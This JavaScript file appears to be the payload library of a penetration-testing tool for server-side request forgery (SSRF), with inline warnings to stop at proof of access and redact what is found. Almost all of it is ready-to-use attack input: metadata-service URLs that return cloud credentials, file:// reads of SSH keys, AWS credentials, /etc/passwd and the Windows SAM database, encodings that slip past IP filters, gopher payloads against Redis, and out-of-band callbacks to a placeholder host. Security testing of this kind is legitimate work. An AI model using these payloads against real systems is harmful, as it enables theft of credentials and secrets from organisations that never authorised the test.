// SSRF payloads. Out-of-band ones call back to the tester's own {CALLBACK_HOST}.

const LIVE_CREDENTIALS = 'Can return working credentials. Stop at proof that they are readable, do not use them, and redact them in your notes.'
const SECRET_FILE = 'Can return private keys or password hashes. Stop at proof that the file is readable and redact it in your notes.'

const ssrfPayloads = {
  cloudMetadata: {
    name: 'Cloud Metadata Services',
    description: 'Cloud provider instance metadata endpoints',
    category: 'Cloud Metadata',
    payloads: [
      {
        name: 'AWS IMDSv1 - Credentials',
        warning: LIVE_CREDENTIALS,
        code: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
      },
      {
        name: 'AWS IMDSv1 - User Data',
        warning: LIVE_CREDENTIALS,
        code: 'http://169.254.169.254/latest/user-data'
      },
      {
        name: 'AWS IMDSv1 - Hostname',
        code: 'http://169.254.169.254/latest/meta-data/hostname'
      },
      {
        name: 'AWS IMDSv2 - Token Request (Step 1)',
        code: 'PUT http://169.254.169.254/latest/api/token\nX-aws-ec2-metadata-token-ttl-seconds: 21600'
      },
      {
        name: 'AWS IMDSv2 - Use Token (Step 2)',
        code: 'http://169.254.169.254/latest/meta-data/\nX-aws-ec2-metadata-token: {TOKEN_FROM_STEP_1}'
      },
      {
        name: 'GCP Metadata - Service Account Token',
        warning: LIVE_CREDENTIALS,
        code: 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\nMetadata-Flavor: Google'
      },
      {
        name: 'GCP Metadata - Project ID',
        code: 'http://metadata.google.internal/computeMetadata/v1/project/project-id\nMetadata-Flavor: Google'
      },
      {
        name: 'Azure Instance Metadata',
        code: 'http://169.254.169.254/metadata/instance?api-version=2021-02-01\nMetadata: true'
      },
      {
        name: 'Azure - Managed Identity Token',
        warning: LIVE_CREDENTIALS,
        code: 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/\nMetadata: true'
      }
    ]
  },
  internalServices: {
    name: 'Internal Services',
    description: 'Common internal service endpoints',
    category: 'Internal Services',
    payloads: [
      {
        name: 'Redis - Info',
        code: 'http://127.0.0.1:6379/'
      },
      {
        name: 'Elasticsearch - Cluster Info',
        code: 'http://127.0.0.1:9200/'
      },
      {
        name: 'Elasticsearch - All Indices',
        code: 'http://127.0.0.1:9200/_cat/indices'
      },
      {
        name: 'Docker API - Containers',
        code: 'http://127.0.0.1:2375/v1.41/containers/json'
      },
      {
        name: 'Docker API - Info',
        code: 'http://127.0.0.1:2375/info'
      },
      {
        name: 'Kubernetes API Server',
        code: 'https://10.0.0.1:443/api/v1/namespaces'
      },
      {
        name: 'Kubernetes - Pods',
        code: 'https://10.0.0.1:443/api/v1/pods'
      },
      {
        name: 'localhost HTTP',
        code: 'http://localhost/'
      },
      {
        name: 'localhost HTTPS',
        code: 'https://localhost/'
      },
      {
        name: 'Internal network scan (example)',
        code: 'http://192.168.1.1/'
      }
    ]
  },
  fileRead: {
    name: 'File Read via file://',
    description: 'Read local files using the file:// protocol',
    category: 'File Read',
    payloads: [
      {
        name: '/etc/passwd (Linux)',
        code: 'file:///etc/passwd'
      },
      {
        name: '/etc/hosts (Linux)',
        code: 'file:///etc/hosts'
      },
      {
        name: '/proc/self/environ (Linux)',
        warning: LIVE_CREDENTIALS,
        code: 'file:///proc/self/environ'
      },
      {
        name: '/proc/self/cmdline (Linux)',
        code: 'file:///proc/self/cmdline'
      },
      {
        name: 'Windows hosts file',
        code: 'file:///C:/Windows/System32/drivers/etc/hosts'
      },
      {
        name: 'Windows SAM database',
        warning: SECRET_FILE,
        code: 'file:///C:/Windows/System32/config/SAM'
      },
      {
        name: 'AWS credentials',
        warning: LIVE_CREDENTIALS,
        code: 'file:///home/ubuntu/.aws/credentials'
      },
      {
        name: 'SSH private key',
        warning: SECRET_FILE,
        code: 'file:///root/.ssh/id_rsa'
      }
    ]
  },
  ipBypass: {
    name: 'IP Encoding Bypasses',
    description: 'Bypass IP-based SSRF filters using alternative representations',
    category: 'IP Bypasses',
    payloads: [
      {
        name: 'Decimal IP (127.0.0.1 → 2130706433)',
        code: 'http://2130706433/'
      },
      {
        name: 'Hex IP (127.0.0.1 → 0x7f000001)',
        code: 'http://0x7f000001/'
      },
      {
        name: 'Octal IP (127.0.0.1 → 0177.0000.0000.0001)',
        code: 'http://0177.0000.0000.0001/'
      },
      {
        name: 'IPv6 Loopback',
        code: 'http://[::1]/'
      },
      {
        name: 'IPv6 Mapped IPv4',
        code: 'http://[::ffff:127.0.0.1]/'
      },
      {
        name: 'Mixed encoding (0x7f.0.0.1)',
        code: 'http://0x7f.0.0.1/'
      },
      {
        name: 'Your own name pointed at 127.0.0.1 in DNS',
        code: 'http://internal.{CALLBACK_HOST}/'
      },
      {
        name: 'Trusted name placed before the @',
        code: 'http://trusted.example@127.0.0.1/'
      },
      {
        name: 'Short form of 127.0.0.1',
        code: 'http://127.1/'
      },
      {
        name: 'All interfaces address',
        code: 'http://0.0.0.0/'
      },
      {
        name: 'URL-encoded address',
        code: 'http://%31%32%37%2e%30%2e%30%2e%31/'
      }
    ]
  },
  protocols: {
    name: 'Protocol Schemes',
    description: 'Non-HTTP protocol schemes for SSRF attacks',
    category: 'Protocols',
    payloads: [
      {
        name: 'Gopher - Redis INFO (read only)',
        code: 'gopher://127.0.0.1:6379/_INFO%0D%0A'
      },
      {
        name: 'Gopher - HTTP request',
        code: 'gopher://127.0.0.1:80/_GET%20/%20HTTP/1.1%0D%0AHost%3A%20localhost%0D%0A%0D%0A'
      },
      {
        name: 'DICT - Memcached stats',
        code: 'dict://127.0.0.1:11211/stats'
      },
      {
        name: 'LDAP - Local directory',
        code: 'ldap://127.0.0.1:389/'
      },
      {
        name: 'FTP - Call back',
        code: 'ftp://{CALLBACK_HOST}:21/'
      },
      {
        name: 'SFTP - Internal host',
        code: 'sftp://127.0.0.1:22/'
      }
    ]
  },
  dnsOob: {
    name: 'DNS / OOB Probes',
    description: 'Out-of-band DNS-based detection payloads',
    category: 'DNS / OOB',
    payloads: [
      {
        name: 'HTTP request, with its DNS lookup',
        code: 'http://{CALLBACK_HOST}/'
      },
      {
        name: 'Internal address as a subdomain (weak allowlists)',
        code: 'http://169.254.169.254.{CALLBACK_HOST}/'
      },
      {
        name: 'Path that marks which input called back',
        code: 'http://{CALLBACK_HOST}/ssrf-probe?input=url'
      },
      {
        name: 'HTTPS OOB',
        code: 'https://{CALLBACK_HOST}/'
      }
    ]
  }
}

export const getAllCategories = () => {
  const categories = new Set()
  Object.values(ssrfPayloads).forEach(group => categories.add(group.category))
  return Array.from(categories)
}

export const getPayloadsByCategory = (category) => {
  return Object.entries(ssrfPayloads).filter(([, group]) => group.category === category)
}
